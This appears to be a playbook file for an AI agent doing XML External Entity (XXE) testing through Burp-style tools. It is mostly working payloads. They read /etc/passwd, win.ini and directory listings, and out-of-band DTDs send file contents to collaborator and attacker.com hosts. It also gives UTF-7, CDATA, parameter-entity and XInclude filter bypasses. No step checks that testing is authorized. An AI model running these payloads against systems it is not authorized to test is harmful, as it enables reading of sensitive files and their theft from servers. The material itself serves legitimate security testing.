# XXE Testing

Test for XML External Entity injection.

## Detection

### Step 1: Find XML Endpoints
Use `get_proxy_http_history_regex`:
```
Content-Type: .*xml
Content-Type: application/x-www-form-urlencoded
\.xml$|\.wsdl$|\.svg$
SOAPAction
```

### Step 2: Basic Entity Test
Send modified XML via `send_http1_request`:

```xml
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe "XXE_TEST">]>
<root>&xxe;</root>
```

If response contains `XXE_TEST` → confirmed XXE.

### Step 3: File Read
```xml
<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

Windows targets:
```xml
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
```

### Step 4: Directory Listing (Java)
```xml
<!ENTITY xxe SYSTEM "file:///etc/">
```

### Step 5: Blind XXE via Collaborator (Professional)
Use `generate_collaborator_payload`, then:

```xml
<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY % xxe SYSTEM "http://{COLLABORATOR_PAYLOAD}/xxe">
  %xxe;
]>
<root>test</root>
```

Out-of-band technique:
```xml
<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "http://{COLLABORATOR}/evil.dtd">
  %dtd;
]>
<root>test</root>
```

evil.dtd (hosted on attacker server):
```xml
<!ENTITY % all "<!ENTITY send SYSTEM 'http://{COLLABORATOR}/?f=%file;'>">
%all;
```

Then `get_collaborator_interactions` to check for DNS/HTTP hits with file content.

## Bypass Techniques

### CDATA Wrapping
If entities in element content are blocked:
```xml
<!DOCTYPE test [
  <!ENTITY % start "<![CDATA[">
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  <!ENTITY % end "]]>">
  <!ENTITY % dtd SYSTEM "http://attacker.com/combine.dtd">
  %dtd;
]>
```

### UTF-7 Encoding
```xml
<?xml version="1.0" encoding="UTF-7"?>
+ADw-+ACE-DOCTYPE+ACA-test+ACA-+AFs-+ADw-+ACE-ENTITY+ACA-xxe+ACA-SYSTEM+ACA-+ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-root+AD4-+ACY-xxe+ADs-+ADw-/root+AD4-
```

### Parameter Entities
When inline DTD is stripped:
```xml
<!DOCTYPE test [
  <!ENTITY % param "<!ENTITY xxe SYSTEM 'file:///etc/passwd'>">
  %param;
]>
<root>&xxe;</root>
```

### XInclude (when DTD blocked)
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>
```

## Response Analysis
- File content in response → critical
- Error exposing file path → useful for enumeration
- Blind interaction in Collaborator → confirmed XXE
- Different error with entity vs without → possible XXE
